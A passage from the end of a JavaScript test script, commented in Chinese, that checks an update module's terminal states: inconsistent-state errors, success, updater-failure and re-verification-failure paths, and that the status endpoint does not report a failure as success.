        inconsistent.errorCode === 'state-inconsistent' && inconsistent.running === false) || JSON.stringify(inconsistent));
    check('J12. 自相矛盾时仍然给出可读的脱敏原因', () =>
      /没有留下终态结果/.test(inconsistent.error || '') || inconsistent.error);
  }

  {
    /* 每条**执行层**路径的终态都必须带 result —— 成功 / updater 失败 / 复验失败。 */
    const paths = [
      { name: '成功', opts: { afterUpgrade: '1.0.0' }, expectPhase: 'latest', expectOk: true },
      { name: 'updater 失败', opts: { runResult: { ok: false, exitCode: 1, stderr: 'boom' } }, expectPhase: 'failed', expectOk: false },
      { name: '复验失败', opts: {}, expectPhase: 'failed', expectOk: false },
    ];
    for (const p of paths) {
      const { update } = harness(p.opts);
      await update.readStatus({});
      await update.runUpdate(updateBody);
      const st = update._internals.state();
      check(`J13.${p.name}：终态有 result、phase 与 ok 一致`, () =>
        (!st.running && st.hasUpdateState && st.hasResult && st.phase === p.expectPhase &&
          update.snapshot().phase === p.expectPhase) || JSON.stringify({ st, snap: update.snapshot() }));
      const got = await update.readStatus({});
      check(`J14.${p.name}：GET 的 ok 与结果一致（不会把失败说成成功）`, () =>
        (got.ok === p.expectOk && got.phase === p.expectPhase) || JSON.stringify(got));
    }
  }

  console.log('');
  console.log(`${pass}/${pass + fail} 通过`);
  process.exitCode = fail ? 1 : 0;
})().catch((err) => {
  console.error(err);
  process.exit(1);
});
